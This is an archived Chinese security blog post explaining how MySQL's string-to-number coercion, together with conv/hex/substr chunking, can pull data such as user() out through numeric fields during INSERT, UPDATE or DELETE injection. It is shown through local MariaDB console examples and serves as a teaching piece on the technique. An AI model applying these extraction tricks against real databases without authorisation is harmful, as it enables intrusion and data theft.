---
title: MySQL在insert-update-delete的注入Tricks
author: beysec
blog_name: Bey0nd 's Blog | 专注于信息安全与黑客技术
blog_url: https://www.beysec.com/
source_url: https://www.beysec.com/security/mysql-injection-in-insert-update-delete.html
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- security
- sqli
- mysql
summary: 看到P牛的一篇文章，提到几个trick，其中在MySQL5.7 INSERT注入方法。 然后找了一些资料学习了一波。 先来看个简单的例子 从上面的例子来看，MySQL对于这种情况下字符串的处理方式，直接当成0来处理。 当字符串与数字进行运算，也是同样的道理。
  实际上，MySQL把字符串当成了8bytes的double类...
license: 版权归原作者所有
content_hash: sha256:458ef220c6ab40b8d5ec4a01ea07d367faa025b08fb8c86eb3a864b6385a56ad
---

> **原文标题**：MySQL在insert-update-delete的注入Tricks
> **作者 / 博客**：beysec（[Bey0nd 's Blog | 专注于信息安全与黑客技术](https://www.beysec.com/)）
> **原文链接**：<https://www.beysec.com/security/mysql-injection-in-insert-update-delete.html>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

看到P牛的一篇文章，提到几个trick，其中在MySQL5.7 INSERT注入方法。
然后找了一些资料学习了一波。

先来看个简单的例子

```sql
MariaDB [sqlitest]> select 'bey0nd' = 0 ;
+--------------+
| 'bey0nd' = 0 |
+--------------+
|            1 |
+--------------+
1 row in set, 1 warning (0.00 sec)
```

```sql
MariaDB [sqlitest]> select 'bey0nd' = 1 ;
+--------------+
| 'bey0nd' = 1 |
+--------------+
|            0 |
+--------------+
1 row in set, 1 warning (0.00 sec)
```

从上面的例子来看，MySQL对于这种情况下字符串的处理方式，直接当成0来处理。

```sql
MariaDB [sqlitest]> select 'bey0nd' + 66 ;
+---------------+
| 'bey0nd' + 66 |
+---------------+
|            66 |
+---------------+
1 row in set, 1 warning (0.00 sec)
```

当字符串与数字进行运算，也是同样的道理。

实际上，MySQL把字符串当成了8bytes的double类型。

如下

```sql
MariaDB [sqlitest]> select (~0+0e0) = ('bey0nd' + ~0) ;
+----------------------------+
| (~0+0e0) = ('bey0nd' + ~0) |
+----------------------------+
|                          1 |
+----------------------------+
1 row in set, 1 warning (0.00 sec)
```

那我们在注入的时候，就可以把一些数据转换为数字的形式，从而获取MySQL数据。

```sql
MariaDB [sqlitest]> select conv(hex(version()), 16, 10);
+------------------------------+
| conv(hex(version()), 16, 10) |
+------------------------------+
| 18446744073709551615         |
+------------------------------+
1 row in set (0.00 sec)
```

而对于转换后的数字，再转换为原有数据时，如果原有数据大于8位。就会出错。所以在获取数据时需要进行拆分。

获取user()为例：

```sql
MariaDB [sqlitest]> select conv(hex(substr(user(),1 + (1-1) * 8, 8 * 1)), 16, 10);
+--------------------------------------------------------+
| conv(hex(substr(user(),1 + (1-1) * 8, 8 * 1)), 16, 10) |
+--------------------------------------------------------+
| 8245931987826405219                                    |
+--------------------------------------------------------+
1 row in set (0.00 sec)

MariaDB [sqlitest]> select conv(hex(substr(user(),1 + (2-1) * 8, 8 * 2)), 16, 10);
+--------------------------------------------------------+
| conv(hex(substr(user(),1 + (2-1) * 8, 8 * 2)), 16, 10) |
+--------------------------------------------------------+
| 107118236496756                                        |
+--------------------------------------------------------+
1 row in set (0.00 sec)
```

转换回去

```sql
MariaDB [sqlitest]> select concat(unhex(conv(8245931987826405219, 10, 16)), unhex(conv(107118236496756, 10, 16)));
+----------------------------------------------------------------------------------------+
| concat(unhex(conv(8245931987826405219, 10, 16)), unhex(conv(107118236496756, 10, 16))) |
+----------------------------------------------------------------------------------------+
| root@localhost                                                                         |
+----------------------------------------------------------------------------------------+
1 row in set (0.01 sec)
```

在遇见insert、update、delete类型的注入时，就可以根据情况来进行构造。
